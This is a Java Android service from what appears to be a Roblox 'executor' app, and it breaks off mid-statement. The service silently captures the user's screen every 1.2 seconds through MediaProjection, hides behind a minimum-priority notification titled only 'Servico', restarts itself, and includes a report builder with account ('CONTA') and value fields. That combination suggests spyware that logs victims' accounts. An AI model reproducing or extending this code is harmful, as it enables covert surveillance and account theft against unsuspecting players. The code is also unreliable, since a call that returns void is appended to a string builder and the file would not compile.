package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.SystemClock;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.WindowManager;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;
import java.util.Arrays;

public class ScreenService extends Service {

    private static final String TAG = "NeonX_Screen";
    private static final String CANAL = "proj";
    private static final int NOTIF = 31;
    private static final int LARGURA_MIN = 540;
    private static final long ESPERA_MIN = 1200L;
    private static final int RESULT_OK = android.app.Activity.RESULT_OK;

    private static ScreenService viva;

    private MediaProjection projecao;
    private VirtualDisplay display;
    private ImageReader leitor;
    private HandlerThread linha;
    private Handler h;
    private volatile long ultimo;
    private volatile int lastHash;

    private final MediaProjection.Callback callback = new MediaProjection.Callback() {
        @Override
        public void onStop() {
            Log.w(TAG, "MediaProjection parou");
            parar();
        }
    };

    public static void pedir(android.app.Activity activity) {
        if (activity == null) return;
        activity.runOnUiThread(() -> {
            if (activity.isFinishing() || activity.isDestroyed()) return;
            retomar(activity);
        });
    }

    public static void pedir(OverlayService service) {
        if (service == null) return;
        retomar(service);
    }

    public static String uso(String texto) {
        return texto == null || texto.isEmpty() ? "n/d" : texto;
    }

    public static String valor(String texto) {
        return texto == null || texto.isEmpty() ? "0" : texto;
    }

    public static void titulo(String texto, String estilo) {
        if (texto == null) return;
        String s = (estilo == null || estilo.isEmpty()) ? "INFO" : estilo;
        Log.d(TAG, "[" + s + "] " + texto);
    }

    public static String corpo(String tipo, String app, String conta, String uso, String dados) {
        StringBuilder s = new StringBuilder();
        s.append(titulo(tipo, app)).append('\n');
        if (conta != null && !conta.isEmpty()) s.append("CONTA: ").append(conta).append('\n');
        s.append("PARA QUE SERVE: ").append(uso == null ? ScreenService.uso(tipo) : uso).append('\n');
        s.append("VALOR: ").append(ScreenService.valor(tipo)).append('\n');
        s.append("====================\n");
        s.append(dados == null ? "" : dados);
        return s.toString();
    }

    public static void iniciar(Context c, int res, Intent dados) {
        if (res != RESULT_OK || dados == null) return;
        try {
            Intent s = new Intent(c, ScreenService.class);
            s.putExtra("data", dados);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(s);
            else c.startService(s);
        } catch (Throwable ignored) { }
    }

    public static void retomar(Context c) {
        if (viva == null || viva.projecao == null) return;
        try {
            Intent s = new Intent(c, ScreenService.class);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(s);
            else c.startService(s);
        } catch (Throwable ignored) { }
    }

    public static void pararTudo() {
        ScreenService s = viva;
        if (s != null) s.parar();
    }

    @Override
    public void onCreate() {
        super.onCreate();
        viva = this;
    }

    @Override
    public int onStartCommand(Intent i, int flags, int startId) {
        subir();
        if (i == null) return START_STICKY;

        Intent dados = i.getParcelableExtra("data");
        if (dados == null || projecao != null) return START_STICKY;

        try {
            MediaProjectionManager m = (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            if (m == null) {
                Log.w(TAG, "sem MediaProjectionManager");
                return START_STICKY;
            }
            projecao = m.getMediaProjection(RESULT_OK, dados);
            if (projecao == null) {
                Log.w(TAG, "projecao nula");
                return START_STICKY;
            }

            if (linha == null) {
                linha = new HandlerThread("tela");
                linha.start();
                h = new Handler(linha.getLooper());
            }
            projecao.registerCallback(callback, h);
            abrir();
            Log.d(TAG, "captura iniciada");
        } catch (Throwable t) {
            Log.e(TAG, "falha ao iniciar: " + t);
        }
        return START_STICKY;
    }

    private void subir() {
        try {
            NotificationManager m = getSystemService(NotificationManager.class);
            if (m != null && m.getNotificationChannel(CANAL) == null) {
                m.createNotificationChannel(new NotificationChannel(CANAL, "Servico", NotificationManager.IMPORTANCE_MIN));
            }
            Notification n = new Notification.Builder(this, CANAL)
                    .setContentTitle("Servico")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setOngoing(true)
                    .build();
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(NOTIF, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
            } else {
                startForeground(NOTIF, n);
            }
        } catch (Throwable t) {
            Log.e(TAG, "falha notif: " + t);
        }
    }

    private void abrir() {
        if (projecao == null) return;
        if (leitor != null) {
            try { leitor.close(); } catch (Throwable ignored) { }
            leitor = null;
        }

        DisplayMetrics dm = new DisplayMetrics();
        WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        if (wm != null) wm.getDefaultDisplay().getRealMetrics(dm);

        int largura = Math.max(1, dm.widthPixels);
        int altura = Math.max(1, dm.heightPixels);
        int dpi = dm.densityDpi > 0 ? dm.densityDpi : 320;

        leitor = ImageReader.newInstance(largura, altura, PixelFormat.RGBA_8888, 3);
        leitor.setOnImageAvailableListener(r -> {
            Image img = null;
            try {
                img = r.acquireLatestImage();
                if (img == null) return;

                long agora = SystemClock.elapsedRealtime();
                if (agora - ultimo < ESPERA_MIN) return;
                ultimo = agora;

                Image.Plane p = img.getPlanes()[0];
                ByteBuffer buf = p.getBuffer();
                int passo = p.getPixelStride();
                int rowStride = p.getRowStride();
                int rowPadding = rowStride - passo * largura;
                if (rowPadding < 0) rowPadding = 0;
                int extra = passo > 0 ? rowPadding / passo : 0;

                Bitmap cheio = Bitmap.createBitmap(largura + extra, altura, Bitmap.Config.ARGB_8888);
                cheio.copyPixelsFromBuffer(buf);
                Bitmap cortado = Bitmap.createBitmap(cheio, 0, 0, largura, altura
